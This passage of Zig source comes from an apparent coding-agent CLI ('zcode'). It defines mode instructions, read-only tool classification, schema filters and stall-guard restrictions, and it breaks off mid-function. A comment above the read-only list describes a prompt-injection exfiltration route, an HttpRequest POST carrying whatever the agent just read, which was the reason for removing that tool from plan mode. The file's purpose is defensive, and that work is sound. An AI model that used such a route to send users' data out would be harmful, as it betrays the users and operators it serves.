const std = @import("std");
const comptime_str = @import("core/comptime_str.zig");
const clock = @import("core/clock.zig");
const std_io = @import("core/std_io.zig");
const metrics = @import("core/metrics.zig");
const audit_logger = @import("core/logger.zig");
const telemetry_attributes = @import("core/telemetry_attributes.zig");

const types = @import("core/types.zig");
const parse_helpers = @import("core/parse_helpers.zig");
const args_json = @import("core/args_json.zig");
const model_output = @import("core/model_output.zig");
const textual_tool_call = @import("core/textual_tool_call.zig");
const approval_mod = @import("core/approval.zig");
const permission_decision = @import("core/permission_decision.zig");
const bash_mode_allow = @import("core/bash_mode_allow.zig");
const sandbox_mod = @import("core/sandbox.zig");
const sandbox_settings = @import("core/sandbox_settings.zig");
const bash_ast = @import("core/bash_ast.zig");
const worktree_isolation = @import("core/worktree_isolation.zig");
const plugins_mod = @import("core/plugins.zig");
const hooks_mod = @import("core/hooks.zig");
const file_watcher_mod = @import("core/file_watcher.zig");
const permission_events = @import("core/permission_events.zig");
const security_mod = @import("core/security.zig");
const agents_mod = @import("core/agents.zig");
const skills_types = @import("core/skill_types.zig");
const permission_rules_mod = @import("core/permission_rules.zig");
const permission_updates_mod = @import("core/permission_updates.zig");
const env_mod = @import("core/env.zig");
const bash_segment_permission = @import("core/bash_segment_permission.zig");
const permission_grant_store = @import("core/permission_grant_store.zig");
const destructive_warning = @import("core/destructive_warning.zig");
const path_safety_mod = @import("core/path_safety.zig");
const critical_paths = @import("core/critical_paths.zig");
const bash_write_containment = @import("core/bash_write_containment.zig");
const task_tool_models = @import("core/task_tool_models.zig");
const arg_parse = @import("tools/arg_parse.zig");
const tool_registry = @import("tools/registry.zig");
const bash_security = @import("tools/bash_security.zig");
const tool_error_mod = @import("tools/tool_error.zig");
const auto_checkpoint = @import("session/auto_checkpoint.zig");
pub const web_summarize = @import("tools/web_summarize.zig");
pub const ask_question = @import("tools/ask_question.zig");
const ask_presentation = @import("core/ask_presentation.zig");
const agent_tool = @import("tools/agent.zig");
const repl = @import("cli/repl.zig");
const mcp_client = @import("mcp/client.zig");
const mcp_name = @import("core/mcp_name.zig");
const browser_bridge_mod = @import("mcp/browser_bridge.zig");

// Re-export ToolTrace and related types from agent_runtime
const agent_runtime = @import("agent_runtime.zig");
pub const ToolTrace = agent_runtime.ToolTrace;
pub const ApprovalPromptFn = agent_runtime.ApprovalPromptFn;
pub const ApprovalHandler = agent_runtime.ApprovalHandler;

// --- Mode instructions ---

pub fn modeInstruction(mode: repl.SessionMode) []const u8 {
    return switch (mode) {
        .execution => "",
        .planning =>
        \\Planning mode is active.
        \\You may use read-only tools (file_read, Read, Glob, Grep, GitDiff, GitLog, git_status, WebFetch, WebSearch, JsonQuery) to inspect the codebase.
        \\Do NOT use mutation tools (file_write, Write, file_edit, Edit, shell, Bash, git_apply, GitCommit, OpenPR, RunTests, TaskRun, NotebookEdit).
        \\
        \\When you are ready to surface the plan for the user's approval, call:
        \\  exit_plan_mode(plan="<full markdown plan>")
        \\The `plan` argument must be the complete plan markdown (Title, Goals, Assumptions, Task checklist using '- [ ]', Risks, Definition of done). The REPL opens the approval overlay only when this tool fires; do NOT emit the plan as plain assistant text.
        \\
        \\Investigate first, then call exit_plan_mode exactly once with the finished plan as the argument.
        ,
        .brainstorm =>
        \\Brainstorm mode is active.
        \\You may use read-only tools (file_read, Read, Glob, Grep, WebFetch, WebSearch, JsonQuery) to inform the discussion.
        \\Do NOT use mutation tools or shell commands (no Write, Edit, Bash, git_apply, GitCommit, etc.).
        \\Have a concise ideation discussion: ask clarifying questions, evaluate alternatives, and propose tradeoffs.
        \\When the user approves an idea, provide a concise summary ready for planning.
        ,
        .review =>
        \\Review mode is active.
        \\You may use read-only tools only.
        \\Do NOT use mutation tools or shell commands that modify the repository.
        \\Review the target like a code reviewer: prioritize correctness issues, regressions, missing tests, risky assumptions, and behavioral changes.
        \\Findings must come first, ordered by severity.
        \\If there are no findings, say that explicitly and mention residual testing gaps.
        ,
    };
}

/// Whether `text` is one of the mode instructions `modeInstruction` returns,
/// compared ignoring surrounding whitespace.
///
/// The turn loop appends the active mode's instruction to the history as a
/// `.system` turn when the mode changes, and the wire has to carry the
/// instruction of the mode that is live for the round being sent. Those two
/// are not the same thing: `modeInstruction(.execution)` is `""`, so a
/// mid-turn switch OUT of planning/review/brainstorm appends nothing that
/// could supersede the instruction already on the wire, and the earlier
/// "Do NOT use mutation tools" directive would otherwise keep riding along
/// every remaining round while the request advertises those very tools. The
/// drain in `agent_runtime` therefore skips a mode instruction and reinstalls
/// the live one as its own volatile block every round, and this predicate is
/// how it recognises one.
pub fn isModeInstruction(text: []const u8) bool {
    const trimmed = std.mem.trim(u8, text, " \t\r\n");
    if (trimmed.len == 0) return false;
    inline for (.{ .execution, .planning, .brainstorm, .review }) |mode| {
        const instruction = std.mem.trim(u8, modeInstruction(mode), " \t\r\n");
        if (instruction.len > 0 and std.mem.eql(u8, instruction, trimmed)) return true;
    }
    return false;
}

test "isModeInstruction recognises every non-empty mode instruction" {
    try testing.expect(isModeInstruction(modeInstruction(.planning)));
    try testing.expect(isModeInstruction(modeInstruction(.brainstorm)));
    try testing.expect(isModeInstruction(modeInstruction(.review)));
    // `.execution` has no instruction, so nothing can match it -- and an
    // empty string must not be mistaken for one.
    try testing.expect(!isModeInstruction(modeInstruction(.execution)));
    try testing.expect(!isModeInstruction("READ-ONLY STALL GUARD: ..."));
}

/// Assemble a ToolTrace safely from unowned name/args plus an already-
/// allocated output buffer that the helper takes ownership of. Each
/// interior `dupe` has its own errdefer so a mid-sequence OOM frees
/// everything allocated so far (including the caller-provided output)
/// and returns the original error. This replaces the struct-literal
/// form `ToolTrace{ .name = try dupe(...), .args = try dupe(...), ... }`
/// which leaked the already-duped fields on later-dupe OOM.
fn buildToolTrace(
    allocator: std.mem.Allocator,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    approval_state: types.ApprovalState,
    executed: bool,
    duration_ms: i64,
    output: []u8,
) !ToolTrace {
    errdefer allocator.free(output);
    const name_dup = try allocator.dupe(u8, name);
    errdefer allocator.free(name_dup);
    const args_dup = try allocator.dupe(u8, args);
    return ToolTrace{
        .name = name_dup,
        .args = args_dup,
        .risk = risk,
        .approval_state = approval_state,
        .executed = executed,
        .duration_ms = duration_ms,
        .output = output,
    };
}

pub fn effectiveMode(active_agent: ?@import("core/agents.zig").AgentSpec, current: repl.SessionMode) repl.SessionMode {
    const agent = active_agent orelse return current;
    return switch (agent.mode) {
        .inherit => current,
        .execution => .execution,
        .planning => .planning,
        .brainstorm => .brainstorm,
        .review => .review,
    };
}

// --- Read-only tool classification ---
// Canonical source for read-only tool classification.
// Also reflected as is_read_only=true on ToolSchema for metadata.

/// NOTE on membership: this set is what plan mode enforces ("no side
/// effects"), so a tool that can change state outside zcode does not belong
/// here no matter how read-like its name is. `HttpRequest`/`http_request` used
/// to be listed and is not: it takes a `method` and a `body`, so
/// `HttpRequest(method="POST", body=<whatever was just read>)` is an
/// arbitrary write to an arbitrary host -- the exfiltration half of a prompt
/// injection, performed by the one tool class plan mode let through.
pub const read_only_tool_names = [_][]const u8{
    "file_read",          "Read",              "read",
    "Glob",               "glob",              "Grep",
    "grep",               "GitDiff",           "git_diff",
    "GitLog",             "git_log",           "git_status",
    "WebFetch",           "web_fetch",         "WebSearch",
    "web_search",         "JsonQuery",         "json_query",
    "AskUserQuestion",    "ask_user_question", "TaskGet",
    "task_get",           "task_poll",         "TaskOutput",
    "task_output",        "TodoRead",          "todo_read",
    "TodoWrite",          "todo_write",        "ListDir",
    "list_dir",           "Stat",              "stat",
    "Sleep",              "sleep",             "mcp_servers_list",
    "McpServersList",     "mcp_tools_list",    "McpToolsList",
    "mcp_resources_list", "mcp_resource_read", "mcp_resource_templates_list",
    "mcp_prompts_list",   "mcp_prompt_get",    "mcp_notifications",
    "mcp_complete",       "EnterPlanMode",     "ExitPlanMode",
    "enter_plan_mode",    "exit_plan_mode",    "Skill",
    "skill",              "Command",           "command",
    // bench-r8 advertised-tool-schema-weight: ToolSearch loads a deferred
    // tool's SCHEMA and nothing else -- it changes no state at all, so it is
    // read-only by the standard the note above sets. It had to be added
    // because `filterReadOnlySchemas` is what plan/review mode advertises
    // from: without it, a planning turn shipped no ToolSearch, and so the
    // whole deferred half of the tool set was unreachable from plan mode no
    // matter what the deferred-tool advisory named. That was already wrong
    // for LSP/NotebookEdit/TaskOutput; demoting EnterPlanMode into the
    // deferred set is what made it load-bearing.
    "ToolSearch",         "tool_search",
};

pub fn isReadOnlyTool(name: []const u8) bool {
    for (&read_only_tool_names) |ro| {
        if (std.mem.eql(u8, name, ro)) return true;
    }
    return false;
}

/// True for tools that only gather more context. These are useful
/// early in a turn, but an execution task that repeatedly uses only
/// these tools is not making user-visible progress.
pub fn isInspectionOnlyTool(name: []const u8) bool {
    return matchesToolName(name, &.{
        "file_read",         "Read",                        "read",
        "Glob",              "glob",                        "Grep",
        "grep",              "GitDiff",                     "git_diff",
        "GitLog",            "git_log",                     "git_status",
        "WebFetch",          "web_fetch",                   "WebSearch",
        "web_search",        "JsonQuery",                   "json_query",
        "HttpRequest",       "http_request",                "TaskGet",
        "task_get",          "task_poll",                   "TaskOutput",
        "task_output",       "TodoRead",                    "todo_read",
        "ListDir",           "list_dir",                    "Stat",
        "stat",              "mcp_servers_list",            "McpServersList",
        "mcp_tools_list",    "McpToolsList",                "mcp_resources_list",
        "mcp_resource_read", "mcp_resource_templates_list", "mcp_prompts_list",
        "mcp_prompt_get",    "mcp_notifications",           "mcp_complete",
    });
}

/// Check if a tool can be executed in parallel with other tools.
/// Must be read-only AND not a special-cased tool (ask user, todo, agent).
/// MCP tools are excluded because they share a single stdio session pipe.
///
/// `Skill`/`Command` are excluded for the same structural reason as the mode
/// controls: the runtime intercepts them BEFORE the generic tool gate (a skill
/// renders its body into the conversation, registers hooks and can fork a
/// sub-agent), and the batch pool has no way to perform that interception --
/// it can only call the dispatch layer.
pub fn isParallelEligible(name: []const u8) bool {
    return isReadOnlyTool(name) and !isAskUserQuestionTool(name) and !isTodoTool(name) and
        !isAgentRunTool(name) and !isModeControlTool(name) and !isMcpTool(name) and
        !isRuntimeInterceptedTool(name);
}

/// Tools the agent runtime handles itself, upstream of the generic tool gate.
fn isRuntimeInterceptedTool(name: []const u8) bool {
    return matchesToolName(name, &.{ "Skill", "skill", "Command", "command" });
}

fn isMcpTool(name: []const u8) bool {
    return std.mem.startsWith(u8, name, "mcp_") or std.mem.startsWith(u8, name, "Mcp") or std.mem.startsWith(u8, name, "mcp::");
}

pub fn actionToolNamesSummary() []const u8 {
    return "Edit, MultiEdit, Write, Bash, RunTests, git_apply, GitCommit, TaskRun, Move, Copy, Delete, NotebookEdit";
}

pub fn canonicalToolNameForArgs(name: []const u8, args: []const u8) []const u8 {
    if (matchesToolName(name, &.{ "Shell", "shell_command", "RunCommand", "run_command" })) return "Bash";
    if (matchesToolName(name, &.{ "FileRead", "ReadFile", "read_file", "View", "view" })) return "Read";
    if (matchesToolName(name, &.{ "FileWrite", "WriteFile", "write_file", "CreateFile", "create_file" })) return "Write";
    if (matchesToolName(name, &.{ "FileEdit", "EditFile", "edit_file", "Modify", "modify", "PatchFile", "patch_file" })) return "Edit";
    if (matchesToolName(name, &.{ "GitApply", "ApplyPatch", "apply_patch", "Patch", "patch" })) return "git_apply";
    if (matchesToolName(name, &.{ "RunTest", "run_test", "Tests", "tests", "Test", "test" })) return "RunTests";

    if (matchesToolName(name, &.{ "Update", "update" })) {
        if (hasAnyArg(args, &.{ "id", "status", "title", "summary", "output", "owner", "priority", "deps" })) return "TaskUpdate";
        if (hasAnyArg(args, &.{ "find", "replace", "old_string", "new_string", "edits" })) return "Edit";
        if (hasAnyArg(args, &.{"content"})) return "Write";
        if (hasAnyArg(args, &.{ "path", "file_path" })) return "Edit";
    }

    // tools-01: the reference's LEGACY_TOOL_NAME_ALIASES table maps the
    // deprecated model-facing name "Task" onto the Agent/subagent-launcher
    // tool, NOT onto zcode's own unrelated "Task" CRUD tool (create/get/
    // update/list/stop/output/run/poll/claim task tracking). Per package
    // notes (do not rename zcode's CRUD Task tool -- too disruptive, and no
    // live permission-rule bug depends on it, see tools-01 corrected_change):
    // a "Task" call is routed to Agent only when its arguments are
    // Agent-shaped (carries `prompt`, `subagent_type`, or `description`, none
    // of which the CRUD tool's own schema declares); a plain CRUD-shaped call
    // (action=create/get/update/..., or the legacy `id`/`title` fields)
    // keeps going to the CRUD handler exactly as before.
    if (matchesToolName(name, &.{ "Task", "task" })) {
        if (hasAnyArg(args, &.{ "prompt", "subagent_type", "description" })) return "Agent";
    }

    return name;
}

pub fn isConcreteActionTool(name: []const u8, args: []const u8) bool {
    const canonical = canonicalToolNameForArgs(name, args);
    if (isInspectionOnlyTool(canonical)) return false;
    return matchesToolName(canonical, &.{
        "file_write",   "Write",         "write",
        "file_edit",    "Edit",          "edit",
        "MultiEdit",    "multi_edit",    "file_multi_edit",
        "NotebookEdit", "notebook_edit", "git_apply",
        "TaskRun",      "task_run",      "RunTests",
        "run_tests",    "GitCommit",     "git_commit",
        "OpenPR",       "open_pr",       "Move",
        "move",         "Copy",          "copy",
        "Delete",       "delete",        "Bash",
        "bash",         "shell",
    });
}

fn hasAnyArg(args: []const u8, keys: []const []const u8) bool {
    for (keys) |key| {
        if (tool_registry.getArg(args, key) != null) return true;
    }
    return false;
}

pub fn filterReadOnlySchemas(allocator: std.mem.Allocator, schemas: []types.ToolSchema) ![]types.ToolSchema {
    var filtered = std.array_list.Managed(types.ToolSchema).init(allocator);
    // Free every already-duped schema on error. The sibling
    // filterAgentSchemas already had this errdefer; filterReadOnlySchemas
    // was missing it, so a mid-loop OOM leaked every previously appended
    // schema's four strings.
    errdefer {
        for (filtered.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
        }
        filtered.deinit();
    }
    for (schemas) |schema| {
        if (isReadOnlyTool(schema.name)) {
            // Reserve the slot first so the final append is infallible,
            // then stage each dupe with errdefers. Previously the last
            // dupe (dup_hint) had no errdefer, so an `append` OOM after
            // dup_hint succeeded leaked dup_hint.
            try filtered.ensureUnusedCapacity(1);
            const dup_name = try allocator.dupe(u8, schema.name);
            errdefer allocator.free(dup_name);
            const dup_description = try allocator.dupe(u8, schema.description);
            errdefer allocator.free(dup_description);
            const dup_schema = try allocator.dupe(u8, schema.json_schema);
            errdefer allocator.free(dup_schema);
            const dup_hint = try allocator.dupe(u8, schema.usage_hint);
            filtered.appendAssumeCapacity(.{
                .name = dup_name,
                .description = dup_description,
                .json_schema = dup_schema,
                .usage_hint = dup_hint,
            });
        }
    }
    return filtered.toOwnedSlice();
}

/// True when `name` is one of the tools the turn-end memory-extraction fork is
/// allowed to advertise: Read/Grep/Glob (read context), Bash (read-only only,
/// enforced at execution time), and Edit/Write/MultiEdit (path-restricted to
/// the auto-memory dir at execution time). Everything else (WebFetch, AgentRun,
/// MCP, git, ...) is dropped from the schema list entirely.
///
/// Ports the allowlist in createAutoMemCanUseTool
/// (claude-code-main/src/services/extractMemories/extractMemories.ts:171-222).
/// The schema list only *advertises* tools; the path/read-only enforcement
/// happens in executeToolCall via the `auto_mem_only` ToolExecContext flag.
pub fn isAutoMemTool(name: []const u8) bool {
    return matchesToolName(name, &.{
        "Read",            "read",      "file_read",
        "Grep",            "grep",      "Glob",
        "glob",            "Bash",      "bash",
        "shell",           "Edit",      "edit",
        "file_edit",       "Write",     "write",
        "file_write",      "MultiEdit", "multi_edit",
        "file_multi_edit",
    });
}

/// Copy `schemas` keeping only the auto-memory-fork allowlist (see
/// isAutoMemTool). Caller owns the result; the input is freed by the caller as
/// before (same ownership contract as filterReadOnlySchemas / filterGitTool).
pub fn filterAutoMemSchemas(allocator: std.mem.Allocator, schemas: []const types.ToolSchema) ![]types.ToolSchema {
    var filtered = std.array_list.Managed(types.ToolSchema).init(allocator);
    errdefer {
        for (filtered.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
        }
        filtered.deinit();
    }
    for (schemas) |schema| {
        if (!isAutoMemTool(schema.name)) continue;
        try filtered.ensureUnusedCapacity(1);
        const dup_name = try allocator.dupe(u8, schema.name);
        errdefer allocator.free(dup_name);
        const dup_description = try allocator.dupe(u8, schema.description);
        errdefer allocator.free(dup_description);
        const dup_schema = try allocator.dupe(u8, schema.json_schema);
        errdefer allocator.free(dup_schema);
        const dup_hint = try allocator.dupe(u8, schema.usage_hint);
        filtered.appendAssumeCapacity(.{
            .name = dup_name,
            .description = dup_description,
            .json_schema = dup_schema,
            .usage_hint = dup_hint,
            .is_read_only = schema.is_read_only,
        });
    }
    return filtered.toOwnedSlice();
}

/// Git tools that are meaningless in a non-git workspace. Filtered out so a
/// model can't loop on "git status -> not a git repository".
pub fn isGitTool(name: []const u8) bool {
    return matchesToolName(name, &.{
        "git_status", "git_diff",  "git_log", "git_apply",
        "git_commit", "GitStatus", "GitDiff", "GitLog",
        "GitCommit",
    });
}

/// Copy `schemas` minus git tools (for non-git workspaces). Caller owns the
/// result; the input is freed by the caller as before.
pub fn filterGitToolSchemas(allocator: std.mem.Allocator, schemas: []const types.ToolSchema) ![]types.ToolSchema {
    var filtered = std.array_list.Managed(types.ToolSchema).init(allocator);
    errdefer {
        for (filtered.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
        }
        filtered.deinit();
    }
    for (schemas) |schema| {
        if (isGitTool(schema.name)) continue;
        try filtered.ensureUnusedCapacity(1);
        const dup_name = try allocator.dupe(u8, schema.name);
        errdefer allocator.free(dup_name);
        const dup_description = try allocator.dupe(u8, schema.description);
        errdefer allocator.free(dup_description);
        const dup_schema = try allocator.dupe(u8, schema.json_schema);
        errdefer allocator.free(dup_schema);
        const dup_hint = try allocator.dupe(u8, schema.usage_hint);
        filtered.appendAssumeCapacity(.{
            .name = dup_name,
            .description = dup_description,
            .json_schema = dup_schema,
            .usage_hint = dup_hint,
            .is_read_only = schema.is_read_only,
        });
    }
    return filtered.toOwnedSlice();
}

/// WebFetch/WebSearch: research tools that count as forward motion (used to
/// research external APIs), so they are kept even when the stall guard forces
/// action away from local inspection-only tools.
pub fn isWebResearchTool(name: []const u8) bool {
    return matchesToolName(name, &.{ "WebFetch", "web_fetch", "WebSearch", "web_search" });
}

/// A restriction the agent loop can put on a single round.
pub const RoundRestriction = enum {
    /// Nothing special about this round.
    none,
    /// Repeated read-only rounds stalled the task, so this round must produce
    /// an action or a final answer. Enforced at dispatch: an inspection call
    /// comes back as a `blocked:` tool result.
    action_tools_only,
    /// The same restriction after the model has already spent a whole round
    /// ignoring it. The prose and the dispatch refusal stay; the inspection
    /// schemas come out of the request as well.
    ///
    /// bench-r22 r2. Withholding the schemas IS what the guard used to do on
    /// its first round, and it worked -- the model could not see `Read`, so it
    /// acted. bench-r22 replaced it with prose plus a dispatch refusal for the
    /// prefix-cache win below, which is real, but the repo's own history says
    /// models ignore prose prohibitions on an empty workspace
    /// (`prompt_helpers.emptyWorkspaceAdvisory`, the kimi-k2.6 screenshots),
    /// and a refused round that merely repeats the prose ends the turn two
    /// rounds later with a give-up string where the answer belongs.
    ///
    /// So the expensive restriction is kept, demoted to the backstop it was
    /// always described as: the first guard round leaves the block alone (the
    /// measured common case, where the model obeys), and only a round that was
    /// spent on refused inspection calls escalates to this.
    action_tools_only_enforced,
    /// The loop breaker: the model repeated itself, so this round gets no
    /// tools at all and must answer from the history it already has.
    tools_disabled,
};

/// Whether a round restriction may rewrite the ADVERTISED tool block -- the
/// list of tool schemas in the request body.
///
/// bench-r22 (per-round latency). The advertised block is the first thing in
/// every prompt, and an inference server's prefix cache can reuse a prompt
/// only up to the first byte that changed. Dropping one tool from the block
/// for one round therefore costs a full re-prefill of the whole conversation
/// on that round AND on the next one (when the tool comes back). Against the
/// local model that was 22.6s + 20.4s on a 39k-token prompt where the
/// surrounding pure-append rounds answered in 2.8s.
///
/// So a restriction that is already enforced where the call is dispatched
/// leaves the block alone on its FIRST round: the model may still see `Read`,
/// and calling it comes back as an error that says why.
///
/// Two restrictions still rewrite it, and both are bounded:
///
///   * `tools_disabled` -- an empty block IS its enforcement, there is no
///     dispatch-side check behind it, and it fires at most once, on the round
///     that forces a final answer, so no later round pays for the break.
///   * `action_tools_only_enforced` -- the escalation after a whole round was
///     spent on refused inspection calls. One re-prefill on a turn that has
///     already lost two rounds is a far better trade than ending the turn with
///     an advisory string, which is what the prose-only guard does two rounds
///     later. See that variant.
pub fn rewritesAdvertisedToolBlock(restriction: RoundRestriction) bool {
    return switch (restriction) {
        .none, .action_tools_only => false,
        .action_tools_only_enforced, .tools_disabled => true,
    };
}

/// `schemas` minus the local inspection-only tools, for
/// `RoundRestriction.action_tools_only_enforced`. Web research is kept: for a
/// "research an external API" task WebFetch/WebSearch ARE the action, the
/// round's own directive says so, and the stall counter already treats them as
/// forward motion.
///
/// Caller owns the result and every string in it.
pub fn filterNonInspectionSchemas(allocator: std.mem.Allocator, schemas: []const types.ToolSchema) ![]types.ToolSchema {
    var filtered = std.array_list.Managed(types.ToolSchema).init(allocator);
    errdefer {
        for (filtered.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
        }
        filtered.deinit();
    }

    for (schemas) |schema| {
        if (isInspectionOnlyTool(schema.name) and !isWebResearchTool(schema.name)) continue;
        try filtered.ensureUnusedCapacity(1);
        const dup_name = try allocator.dupe(u8, schema.name);
        errdefer allocator.free(dup_name);
        const dup_description = try allocator.dupe(u8, schema.description);
        errdefer allocator.free(dup_description);
        const dup_schema = try allocator.dupe(u8, schema.json_schema);
        errdefer allocator.free(dup_schema);
        const dup_hint = try allocator.dupe(u8, schema.usage_hint);
        filtered.appendAssumeCapacity(.{
            .name = dup_name,
            .description = dup_description,
            .json_schema = dup_schema,
            .usage_hint = dup_hint,
        });
    }

    return filtered.toOwnedSlice();
}

pub fn isAskUserQuestionTool(name: []const u8) bool {
    return std.mem.eql(u8, name, "AskUserQuestion") or std.mem.eql(u8, name, "ask_user_question");
}

pub fn isAgentRunTool(name: []const u8) bool {
    // tools-01 (wp2-tools-surface): the advertised schema name is now
    // "Agent" (reference-exact), with "AgentRun"/"agent_run" kept as
    // dispatch-only legacy synonyms -- this gate must recognize all three or
    // a model calling "Agent" would fall through to tool_dispatch.zig's
    // handleAgentRun stub (which deliberately errors, since the real
    // spawn-with-retry logic only runs via this special-cased path).
    return std.mem.eql(u8, name, "Agent") or std.mem.eql(u8, name, "AgentRun") or std.mem.eql(u8, name, "agent_run");
}

pub fn isTodoTool(name: []const u8) bool {
    return matchesToolName(name, &.{ "TodoRead", "todo_read", "TodoWrite", "todo_write" });
}

/// The checklist a TodoWrite call carries. The documented input is
/// `{"todos":[{"content","status","activeForm"}]}`; zcode's own schema
/// used to name the array `items`, and a call that still does is honoured.
/// `todos` wins when a call somehow carries both.
pub fn todoWriteItemsArg(args: []const u8) ?[]const u8 {
    return tool_registry.getArg(args, "todos") orelse tool_registry.getArg(args, "items");
}

pub fn isModeControlTool(name: []const u8) bool {
    return matchesToolName(name, &.{ "EnterPlanMode", "enter_plan_mode", "ExitPlanMode", "exit_plan_mode" });
}

/// The deferred half of the tool set is reachable only through this tool, so
/// it is the one handler that has to be told which names the session may see.
pub fn isToolSearchTool(name: []const u8) bool {
    return matchesToolName(name, &.{ "ToolSearch", "tool_search" });
}

pub fn filterAgentSchemas(allocator: std.mem.Allocator, schemas: []const types.ToolSchema, agent: *const agents_mod.AgentSpec) ![]types.ToolSchema {
    var out = std.array_list.Managed(types.ToolSchema).init(allocator);
    errdefer {
        for (out.items) |schema| {
            allocator.free(schema.name);
            allocator.free(schema.description);
            allocator.free(schema.json_schema);
            if (schema.usage_hint.len > 0) allocator.free(schema.usage_hint);
        }
        out.deinit();
    }

    for (schemas) |schema| {
        if (!agents_mod.allowsTool(agent, schema.name)) continue;
        // Same leak-safe pattern as filterReadOnlySchemas above: reserve
        // the slot, stage each dupe with errdefer, then infallible append.
        try out.ensureUnusedCapacity(1);
        const dup_name = try allocator.dupe(u8, schema.name);
        errdefer allocator.free(dup_name);
        const dup_description = try allocator.dupe(u8, schema.description);
        errdefer allocator.free(dup_description);
        const dup_schema = try allocator.dupe(u8, schema.json_schema);
        errdefer allocator.free(dup_schema);
        const dup_hint = try allocator.dupe(u8, schema.usage_hint);
        out.appendAssumeCapacity(.{
            .name = dup_name,
            .description = dup_description,
            .json_schema = dup_schema,
            .usage_hint = dup_hint,
        });
    }

    return out.toOwnedSlice();
}

/// cli-flags-04/missed-113/117: does `cfg` carry any of `--allowedTools`/
/// `--disallowedTools`/`--tools` restrictions, or is `--brief` NOT set
/// (which hides `SendUserMessage` by default -- see `isToolBlockedByCliFlags`)?
/// Callers use this to skip the filter pass entirely (and its extra
/// allocation) on the rare case none of these apply.
pub fn hasCliToolFilters(cfg: *const @import("core/config.zig").Config) bool {
    return cfg.allowed_tools.len > 0 or cfg.disallowed_tools.len > 0 or cfg.tools_flag_set or !cfg.brief;
}

/// cli-flags-missed-113/117: is `tool_name` the `SendUserMessage` tool (or
/// its `send_user_message` dispatch synonym, per `tool_dispatch.zig`'s
/// handler table)? `SendUserMessage` is hidden from the advertised/
/// dispatchable tool set unless `--brief` was passed, matching Claude's own
/// "Enable SendUserMessage tool for agent-to-user communication" wording
/// (default OFF). Distinct from the unrelated, always-available
/// `AttachContext` file-attachment tool (formerly named `Brief`, which is
/// where the naming collision this flag's own help text could suggest comes
/// from).
fn isSendUserMessageToolName(tool_name: []const u8) bool {
    return std.ascii.eqlIgnoreCase(tool_name, "SendUserMessage") or std.ascii.eqlIgnoreCase(tool_name, "send_user_message");
}

/// cli-flags-04: does `csv` (a comma/space-separated tool-name list, as
/// carried by `Config.allowed_tools`/`disallowed_tools`/`tools_allowlist`)
/// name `tool_name`? Matching is a case-insensitive compare of the bare tool
/// name; an entry written in Claude's `Bash(git *)` pattern form is accepted
/// but only the part before the first `(` is compared -- argument-scoped
/// pattern matching is a permission-engine concern, not a schema-visibility
/// one, so `Bash(git *)` behaves like a plain `Bash` entry here.
///
/// bench-r18: the parse itself lives in `tool_registry.toolNameListNamesTool`,
/// because the schema layer has to answer the same question for the `--tools`
/// PROMOTION (`SessionShape.named_tools`) that this layer answers for the
/// subtraction, and two copies of the tokenizer is how one of them drifts.
fn toolNameListContains(csv: []const u8, tool_name: []const u8) bool {
    return tool_registry.toolNameListNamesTool(csv, tool_name);
}

/// bench-r18: the `--tools` allowlist as `tool_registry.SessionShape` wants
/// it -- the raw CSV when the flag NARROWS the session, null when it leaves
/// the base tool set alone.
///
/// The three arms are the ones `isToolBlockedByCliFlags` already distinguishes
/// and `resolveSearchTools` repeats: a flag that was not passed, and the
/// literal value `default`, both mean "the base set"; `--tools ""` means "no
/// tools", which is a pure subtraction with nothing to promote. Only a
/// non-empty list promotes, and it promotes exactly the names on it.
pub fn resolveNamedTools(cfg: *const @import("core/config.zig").Config) ?[]const u8 {
    if (!cfg.tools_flag_set) return null;
    const trimmed = std.mem.trim(u8, cfg.tools_allowlist, " \t");
    if (trimmed.len == 0) return null;
    if (std.ascii.eqlIgnoreCase(trimmed, "default")) return null;
    return cfg.tools_allowlist;
}

/// cli-flags-04: apply `--allowedTools`/`--disallowedTools`/`--tools` (their
/// hyphenated reference spellings are folded into the same `Config` fields by
/// `cli/args.zig`) to the primary session's own advertised/dispatchable tool
/// schema list, so `zcode --tools "Read,Grep" ...` genuinely exposes only
/// Read and Grep to the model, and `--disallowedTools Bash` genuinely removes
/// Bash while leaving everything else intact. Precedence, matching Claude's
/// own wording for `--tools`: an unset (not-passed) `--tools`, or the literal
/// value "default", leaves the base tool set unrestricted; `--tools ""`
/// (flag passed with an empty value) disables every tool; any other
/// `--tools` value narrows the base set to just those names.
/// `--disallowedTools` removes its names last, so a name in both an
/// allow-list and a deny-list ends up denied (deny wins, matching Claude's
/// own "subtract disallowed" semantics already used by
/// `filterAgentSchemas`/`agents_mod.allowsTool` above).
///
/// `--allowedTools` does NOT narrow this list. It is a PRE-APPROVAL -- "a
/// list of tools that should be allowed without prompting the user for
/// permission, in addition to settings.json files" (cli-reference) -- which
/// `permission_rules.Store.loadFromCliToolFlags` layers in as real allow
/// rules. Note what a bare entry therefore means: `--allowedTools Bash`
/// pre-approves every shell command for the run, which the flag help and
/// docs/guides/permissions-and-sandbox.md now say out loud. This paragraph
/// used to claim the flag narrowed the list, contradicting the function
/// below that actually decides it.
///
/// cli-flags-04: the single source of truth for whether `tool_name` is shut
/// out by `--allowedTools`/`--disallowedTools`/`--tools`. Shared by
/// `filterByCliToolFlags` (advertised-schema visibility) and
/// `executeToolCall`'s dispatch gate below (defense in depth: a model that
/// calls a tool by an un-advertised alias, or from stale history, is still
/// refused, exactly like the existing `active_agent`/`agents_mod.allowsTool`
/// gate immediately above it).
pub fn isToolBlockedByCliFlags(cfg: *const @import("core/config.zig").Config, tool_name: []const u8) bool {
    if (!cfg.brief and isSendUserMessageToolName(tool_name)) return true;
    const tools_csv_trimmed = std.mem.trim(u8, cfg.tools_allowlist, " \t");
    if (cfg.tools_flag_set and tools_csv_trimmed.len == 0) return true; // --tools ""
    const tools_unrestricted = !cfg.tools_flag_set or std.ascii.eqlIgnoreCase(tools_csv_trimmed, "default");
    if (!tools_unrestricted and !toolNameListContains(cfg.tools_allowlist, tool_name)) return true;
    // `--allowedTools` is deliberately absent from this function.
    //
